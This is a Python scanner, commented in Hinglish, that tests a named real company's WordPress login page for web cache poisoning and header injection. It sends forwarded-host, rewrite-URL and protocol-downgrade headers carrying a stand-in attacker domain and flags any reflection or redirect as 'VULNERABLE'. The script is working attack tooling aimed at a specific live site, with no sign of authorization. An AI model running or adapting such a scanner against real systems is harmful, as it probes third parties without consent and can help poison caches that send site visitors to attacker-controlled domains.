import requests
import time
import random
from colorama import Fore, Back, Style, init
from urllib3.exceptions import InsecureRequestWarning

# Colors init
init(autoreset=True)
requests.packages.urllib3.disable_warnings(category=InsecureRequestWarning)

TARGET = "https://everphone.com/wp-login.php"
POISON_DOMAIN = "evil-cache-test.com"

# Headers jo Cache ko trick karne ke liye use hote hain
CACHE_BUSTERS = [
    {"X-Forwarded-Host": POISON_DOMAIN},
    {"X-Host": POISON_DOMAIN},
    {"X-Forwarded-Server": POISON_DOMAIN},
    {"X-Forwarded-Scheme": "http"}, # Protocol Downgrade
    {"X-Forwarded-Proto": "http"},  # Protocol Downgrade
    {"X-Original-URL": "/wp-login.php"},
    {"X-Rewrite-URL": "/wp-login.php"}
]

def analyze_response(response, attack_name):
    # Check 1: Kya hamara domain body me dikha?
    if POISON_DOMAIN in response.text:
        return True, "REFLECTED IN BODY"
    
    # Check 2: Kya Location Header (Redirect) me dikha?
    if 'Location' in response.headers and POISON_DOMAIN in response.headers['Location']:
        return True, "OPEN REDIRECT / HEADER INJECTION"
    
    # Check 3: Cache Headers Analyze
    cache_tags = ['X-Cache', 'CF-Cache-Status', 'X-Drupal-Cache', 'X-Varnish', 'Age']
    detected_cache = []
    for tag in cache_tags:
        if tag in response.headers:
            detected_cache.append(f"{tag}: {response.headers[tag]}")
    
    if detected_cache:
        return False, f"Cache Headers Found: {', '.join(detected_cache)}"
    
    return False, "No Reflection / No Cache Info"

def run_hyper_scan():
    print(Fore.CYAN + Style.BRIGHT + f"[*] Starting Cache & Protocol Manipulation on: {TARGET}")
    print(Fore.YELLOW + "---------------------------------------------------------------")

    # Baseline request
    try:
        base_resp = requests.get(TARGET, verify=False, timeout=10)
        print(Fore.WHITE + f"[*] Baseline Size: {len(base_resp.content)} bytes | Status: {base_resp.status_code}")
    except:
        print(Fore.RED + "[-] Connection Failed.")
        return

    print(Fore.YELLOW + "---------------------------------------------------------------")

    for header in CACHE_BUSTERS:
        # Dictionary key aur value nikalna
        key = list(header.keys())[0]
        val = list(header.values())[0]
        
        display_name = f"{key}: {val}"
        print(Fore.MAGENTA + f"[*] Testing Injection: {display_name} ...", end="\r")
        
        # Headers prepare karna
        req_headers = {
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64)",
            "Accept": "*/*"
        }
        req_headers.update(header)

        try:
            # Request bhejna
            resp = requests.get(TARGET, headers=req_headers, verify=False, timeout=8)
            
            # Analyze Result
            is_vuln, message = analyze_response(resp, display_name)
            
            # Difference check (Agar size change hua to shaq hai)
            size_diff = len(resp.content) - len(base_resp.content)
            
            if is_vuln:
                print(Fore.GREEN + Style.BRIGHT + f"[+] VULNERABLE! [{display_name}] -> {message}")
                print(Fore.GREEN + f"    Status: {resp.status_code} | Size Diff: {size_diff}")
            
            elif abs(size_diff) > 200:
                # Agar size mein bada antar hai, to shayad page badal gaya hai
                print(Fore.YELLOW + Style.BRIGHT + f"[?] ANOMALY DETECTED [{display_name}]")
                print(Fore.YELLOW + f"    Size changed by {size_diff} bytes (Protocol downgrade might have changed https->http links)")
            
            else:
                print(Fore.BLUE + f"[-] Failed: {display_name:<35} | {message}")

        except Exception as e:
            print(Fore.RED + f"[!] Error testing {display_name}")

    print(Fore.CYAN + "\n[*] Scan Complete.")

if __name__ == "__main__":
    run_hyper_scan()
